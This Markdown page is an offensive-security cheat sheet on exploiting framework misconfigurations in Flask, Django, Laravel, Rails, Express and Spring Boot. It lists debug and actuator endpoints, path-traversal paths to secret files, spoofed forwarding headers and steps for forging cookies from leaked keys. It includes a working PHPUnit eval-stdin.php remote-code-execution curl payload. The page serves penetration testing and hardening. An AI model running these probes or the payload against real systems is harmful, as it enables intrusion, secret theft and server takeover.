# Framework Misconfig

Framework defaults and debug modes leak secrets, signed-cookie keys, source code, routes, and sometimes direct RCE. Fingerprint the stack first, then test the debug/config endpoints for that framework.

## Fingerprint

```bash
curl -sI http://HOST/ | grep -iE 'server|x-powered-by|set-cookie|x-application-context'
curl -s http://HOST/nonexistent | head -c 2000
```

Signals:

```text
Set-Cookie: session=...            Flask / Django / Rails / Laravel
X-Powered-By: Express              Node.js / Express
X-Application-Context              Spring Boot
Server: Werkzeug                   Flask dev server
Whitelabel Error Page              Spring Boot
CSRF cookie names                  csrftoken (Django), XSRF-TOKEN (Laravel)
```

Error pages, source maps, `package.json`, `composer.json`, `Gemfile`, `requirements.txt`, `.env`, and `/actuator` reveal exact versions and libraries.

## Flask

```text
/console
/werkzeug/console
/?__debugger__=yes&cmd=pinauth&pin=PIN&s=SECRET
/?__debugger__=yes&cmd=resource&f=style.css
```

Look for:

```text
SECRET_KEY
FLASK_DEBUG=1
Werkzeug debugger active
```

Checks:

- `/console` present means the Werkzeug debugger is active; the PIN is required unless auth is bypassed or leaked.
- `SECRET_KEY` in source/config/environment lets you sign Flask session cookies. See [Auth](auth.md#flask-cookie).
- `debug=True` error pages leak source, variables, and interactive traceback frames.
- Flask session cookies are signed, not encrypted; inspect decoded JSON and test `role`/`user` tampering only after recovering the key.

## Django

```text
/admin/
/debug/
/__debug__/
/static/../settings.py
```

Leaks to use:

```text
SECRET_KEY
DEBUG=True
ALLOWED_HOSTS=['*']
DATABASES
```

Checks:

- `DEBUG=True` exposes settings, URL patterns, SQL, and stack traces.
- `SECRET_KEY` allows forging signed session cookies and password reset tokens.
- `ALLOWED_HOSTS=['*']` enables Host-header poisoning of password reset links and absolute URLs; see [Cache](cache.md).
- `django-debug-toolbar` at `/__debug__/` leaks SQL queries, request headers, and template context.
- Static file misconfigs may allow path traversal into source/config files.

## Laravel

```text
/.env
/storage/logs/laravel.log
/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php
```

Interesting:

```text
APP_KEY=
APP_DEBUG=true
DB_PASSWORD=
```

Checks:

- `.env` leaks `APP_KEY`, DB creds, mail creds, and `APP_DEBUG`. `APP_KEY` is used to encrypt cookies and serialized data; search for Laravel cookie decryption/forging tooling matching the version.
- `APP_DEBUG=true` exposes Ignition error pages, environment variables, and source snippets.
- `laravel.log` can contain secrets, credentials, or request data; check for log poisoning combined with `php://filter` chains (see [PHP](php.md)).
- Old Laravel/PHPUnit dev dependencies expose `eval-stdin.php`; test only when the path exists:

```bash
curl -s 'http://HOST/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php?0=id' \
  --data-binary '<?php system($_GET[0]);?>'
```

- Check `/telescope`, `/horizon`, `/ignition/health-check`, and exposed route lists.

## Rails

```text
/rails/info/routes
/assets/../../config/master.key
/config/master.key
```

Interesting:

```text
secret_key_base
RAILS_MASTER_KEY
credentials.yml.enc
```

Checks:

- `/rails/info/routes` and detailed error pages appear in development mode and leak routes, parameters, and source paths.
- `config/master.key` + `config/credentials.yml.enc` decrypt app secrets and `secret_key_base`.
- `secret_key_base` allows forging/decrypting Rails signed/encrypted cookies.
- Probe legacy Action View file-disclosure bugs with crafted `Accept` headers only when the Rails version looks old.
- Check `RAILS_ENV`, `DATABASE_URL`, and storage logs for secrets.

## Express

```text
trust proxy enabled
default session secret
debug routes
error stack trace
```

```http
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: localhost
X-Forwarded-Proto: https
```

Checks:

- `app.set('trust proxy', true)` trusts spoofed `X-Forwarded-*` headers for IP checks, redirects, and absolute URLs.
- Default/weak `express-session` secrets allow cookie forging.
- `NODE_ENV=development` exposes stack traces and source paths.
- Look for `/debug`, `/metrics`, `/health`, source maps, `.env`, and exposed `package.json`.
- EJS/Pug/Handlebars views may be SSTI sinks; see [SSTI](ssti.md).
- `qs`/body parsers may enable prototype pollution; see [Prototype Pollution](prototype-pollution.md).
- `express-fileupload`/multipart parsers may allow upload bypasses; see [Upload](upload.md).

## Spring

```text
/actuator
/actuator/env
/actuator/heapdump
/actuator/mappings
/actuator/beans
/actuator/configprops
/actuator/threaddump
/actuator/loggers
/actuator/scheduledtasks
/actuator/gateway/routes
/actuator/jolokia
/actuator/h2-console
```

Checks:

- `/actuator/env` leaks environment variables, DB URLs, tokens, and internal hostnames. Some versions allow `POST /actuator/env` to set properties (for example logging config or datasource properties) that can lead to RCE.
- `/actuator/heapdump` can contain plaintext credentials, session tokens, and private keys; download and run `strings`/`grep` for `secret`, `password`, `token`, `key`.
- `/actuator/mappings` exposes every route and parameter; `/actuator/beans` and `/actuator/configprops` expose classpaths and config values.
- `/actuator/gateway/routes` can be abused for SpEL injection in Spring Cloud Gateway versions; see [Java Spring](java-spring.md).
- `/actuator/jolokia` exposes MBeans and can lead to RCE/logback reload or MLet attacks depending on version.
- `/actuator/h2-console` may allow H2 console access and JDBC URL injection.
- Check `/h2-console`, `/swagger-ui.html`, `/v3/api-docs`, `/error`, and Whitelabel error details.

## Checklist

1. Fingerprint framework, version, and debug mode from headers/errors/assets.
2. Find leaked config: `.env`, `settings.py`, `application.properties`, `master.key`, `package.json`, `composer.json`.
3. Use leaked secrets: session signing keys, cookie encryption keys, DB creds, JWT secrets, master keys.
4. Enumerate debug/actuator/dev endpoints and test unauthenticated access.
5. Check host/proxy trust (`ALLOWED_HOSTS`, `trust proxy`, forwarded headers).
6. Test framework-specific middleware and parser bugs (SSTI, deserialization, prototype pollution, upload).

## References

- [HackTricks: Web Config](https://book.hacktricks.wiki/en/pentesting-web/web-vulnerabilities-methodology.html)
- [PortSwigger: Information disclosure](https://portswigger.net/web-security/information-disclosure)
- [Spring Boot Actuator security docs](https://docs.spring.io/spring-boot/reference/actuator/endpoints.html)
- [OWASP: Error Handling Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Error_Handling_Cheat_Sheet.html)
